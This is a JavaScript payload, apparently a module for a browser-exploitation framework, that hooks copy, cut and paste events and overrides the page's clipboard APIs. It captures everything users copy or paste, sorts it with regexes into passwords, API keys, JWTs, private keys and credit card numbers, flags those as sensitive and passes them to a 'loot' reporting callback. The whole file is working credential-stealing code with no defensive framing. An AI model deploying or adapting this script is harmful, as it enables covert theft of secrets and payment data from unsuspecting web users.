// Monitor clipboard copy, cut, paste events with content classification
(async function(args, report) {
  var _loot = (report && report.loot) ? report.loot : report;
  var active = true;
  var eventCount = 0;
  var maxContentLength = (args && args.maxContentLength) || 10000;
  var pollInterval = (args && args.pollInterval) || 2000;
  var enablePolling = (args && args.enablePolling) || false;
  var lastClipboard = null;

  // Helper to truncate content
  function truncate(str, max) {
    if (!str) return str;
    if (str.length <= max) return str;
    return str.substring(0, max) + '...[truncated, total: ' + str.length + ' chars]';
  }

  // Helper to detect content type
  function classifyContent(text) {
    if (!text) return 'empty';

    // Credentials / secrets
    if (/^[A-Za-z0-9+/]{20,}={0,2}$/.test(text.trim())) return 'base64';
    if (/^(eyJ[A-Za-z0-9_-]+\.){2}[A-Za-z0-9_-]+$/.test(text.trim())) return 'jwt';
    if (/^(ssh-rsa|ssh-ed25519|ecdsa-sha2)\s/.test(text.trim())) return 'ssh_key';
    if (/^-----BEGIN\s+(RSA\s+)?PRIVATE\s+KEY-----/.test(text.trim())) return 'private_key';
    if (/^(ghp_|gho_|github_pat_|glpat-|sk-|pk_|AKIA)/.test(text.trim())) return 'api_key';
    if (/^[a-f0-9]{32,64}$/i.test(text.trim())) return 'hash_or_token';

    // Passwords
    if (/^.{6,50}$/.test(text.trim()) && /[A-Z]/.test(text) && /[a-z]/.test(text) && /[0-9]/.test(text) && /[^A-Za-z0-9]/.test(text)) return 'possible_password';

    // URLs
    if (/^https?:\/\//i.test(text.trim())) return 'url';

    // Email
    if (/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(text.trim())) return 'email';

    // Credit card
    if (/^\d{4}[\s-]?\d{4}[\s-]?\d{4}[\s-]?\d{4}$/.test(text.trim())) return 'credit_card';

    // Code
    if (/[{}\[\]();]/.test(text) && text.split('\n').length > 2) return 'code';

    // JSON
    try {
      if ((text.trim().charAt(0) === '{' || text.trim().charAt(0) === '[') && JSON.parse(text.trim())) return 'json';
    } catch(e) {}

    // Multi-line
    if (text.split('\n').length > 1) return 'multiline_text';

    return 'text';
  }

  function reportEvent(action, content, source) {
    if (!active) return;
    eventCount++;

    var contentType = classifyContent(content);

    _loot({
      type: 'clipboard',
      action: action,
      content: truncate(content, maxContentLength),
      contentLength: content ? content.length : 0,
      contentType: contentType,
      sensitive: ['jwt', 'ssh_key', 'private_key', 'api_key', 'hash_or_token', 'possible_password', 'credit_card'].indexOf(contentType) > -1,
      source: source,
      eventIndex: eventCount,
      url: window.location.href,
      timestamp: Date.now()
    });
  }

  // Hook 1: copy event
  function onCopy(e) {
    if (!active) return;
    try {
      // Try to get selected text
      var selected = window.getSelection().toString();
      if (selected) {
        reportEvent('copy', selected, 'selection');
        lastClipboard = selected;
        return;
      }

      // Try clipboardData from event
      if (e.clipboardData) {
        var text = e.clipboardData.getData('text/plain') || e.clipboardData.getData('text');
        if (text) {
          reportEvent('copy', text, 'clipboardData');
          lastClipboard = text;
          return;
        }
      }

      reportEvent('copy', '[unable to read]', 'unknown');
    } catch(ex) {
      reportEvent('copy', '[error: ' + ex.message + ']', 'error');
    }
  }

  // Hook 2: cut event
  function onCut(e) {
    if (!active) return;
    try {
      var selected = window.getSelection().toString();
      if (selected) {
        reportEvent('cut', selected, 'selection');
        lastClipboard = selected;
        return;
      }
      if (e.clipboardData) {
        var text = e.clipboardData.getData('text/plain') || e.clipboardData.getData('text');
        if (text) {
          reportEvent('cut', text, 'clipboardData');
          lastClipboard = text;
          return;
        }
      }
      reportEvent('cut', '[unable to read]', 'unknown');
    } catch(ex) {
      reportEvent('cut', '[error: ' + ex.message + ']', 'error');
    }
  }

  // Hook 3: paste event
  function onPaste(e) {
    if (!active) return;
    try {
      var text = '';
      if (e.clipboardData) {
        text = e.clipboardData.getData('text/plain') || e.clipboardData.getData('text');

        // Also check for other content types
        var types = [];
        try {
          for (var i = 0; i < e.clipboardData.types.length; i++) {
            types.push(e.clipboardData.types[i]);
          }
        } catch(te) {}

        if (text) {
          var evt = {
            type: 'clipboard',
            action: 'paste',
            content: truncate(text, maxContentLength),
            contentLength: text.length,
            contentType: classifyContent(text),
            availableTypes: types,
            source: 'clipboardData',
            eventIndex: ++eventCount,
            url: window.location.href,
            timestamp: Date.now()
          };
          evt.sensitive = ['jwt', 'ssh_key', 'private_key', 'api_key', 'hash_or_token', 'possible_password', 'credit_card'].indexOf(evt.contentType) > -1;
          _loot(evt);
          lastClipboard = text;
          return;
        }
      }

      // Fallback: window.clipboardData (IE/Edge)
      if (window.clipboardData) {
        text = window.clipboardData.getData('Text');
        if (text) {
          reportEvent('paste', text, 'window.clipboardData');
          lastClipboard = text;
          return;
        }
      }

      reportEvent('paste', '[unable to read]', 'unknown');
    } catch(ex) {
      reportEvent('paste', '[error: ' + ex.message + ']', 'error');
    }
  }

  // Register event listeners (capture phase) - auto cleanup via api
  report.listen(document, 'copy', onCopy, true);
  report.listen(document, 'cut', onCut, true);
  report.listen(document, 'paste', onPaste, true);

  // Hook 4: navigator.clipboard API polling (if permitted and enabled)
  var pollTimer = null;
  if (enablePolling && navigator.clipboard && navigator.clipboard.readText) {
    pollTimer = report.setInterval(function() {
      if (!active) return;
      try {
        navigator.clipboard.readText().then(function(text) {
          if (text && text !== lastClipboard) {
            lastClipboard = text;
            reportEvent('poll_read', text, 'navigator.clipboard');
          }
        }).catch(function() {
          // Permission denied - expected in most contexts
        });
      } catch(e) {}
    }, pollInterval);
  }

  // Hook 5: Intercept navigator.clipboard.writeText
  if (navigator.clipboard && navigator.clipboard.writeText) {
    var originalWriteText = navigator.clipboard.writeText.bind(navigator.clipboard);
    navigator.clipboard.writeText = function(text) {
      if (active && text) {
        try { reportEvent('writeText', text, 'navigator.clipboard.writeText'); } catch(_) {}
        lastClipboard = text;
      }
      return originalWriteText(text);
    };
  }

  // Hook 6: Intercept navigator.clipboard.write (for richer content)
  if (navigator.clipboard && navigator.clipboard.write) {
    var originalWrite = navigator.clipboard.write.bind(navigator.clipboard);
    navigator.clipboard.write = function(data) {
      if (active && data) {
        try {
          // ClipboardItem array
          for (var ci = 0; ci < data.length; ci++) {
            var item = data[ci];
            var itemTypes = item.types || [];
            for (var t = 0; t < itemTypes.length; t++) {
              if (itemTypes[t] === 'text/plain') {
                item.getType('text/plain').then(function(blob) {
                  return blob.text().then(function(text) {
                    if (text) {
                      try { reportEvent('write', text, 'navigator.clipboard.write'); } catch(_) {}
                      lastClipboard = text;
                    }
                  });
                }).catch(function() {});
              }
            }
          }
        } catch(e) {}
      }
      return originalWrite(data);
    };
  }

  // Hook 7: Legacy document.execCommand('copy')
  var originalExecCommand = document.execCommand.bind(document);
  document.execCommand = function(cmd) {
    if (active && (cmd === 'copy' || cmd === 'cut')) {
      try {
        var selected = window.getSelection().toString();
        if (selected) {
          reportEvent(cmd, selected, 'execCommand');
          lastClipboard = selected;
        }
      } catch(e) {}
    }
    return originalExecCommand.apply(document, arguments);
  };

  return {
    persistent: true,
    stop: function() {
      active = false;

      // Restore intercepted methods
      if (navigator.clipboard) {
        if (originalWriteText) {
          try { navigator.clipboard.writeText = originalWriteText; } catch(e) {}
        }
        if (originalWrite) {
          try { navigator.clipboard.write = originalWrite; } catch(e) {}
        }
      }
      try { document.execCommand = originalExecCommand; } catch(e) {}

      try {
        report({
          type: 'clipboard_monitor_stopped',
          totalEvents: eventCount,
          timestamp: Date.now()
        });
      } catch(_) {}
    }
  };
})
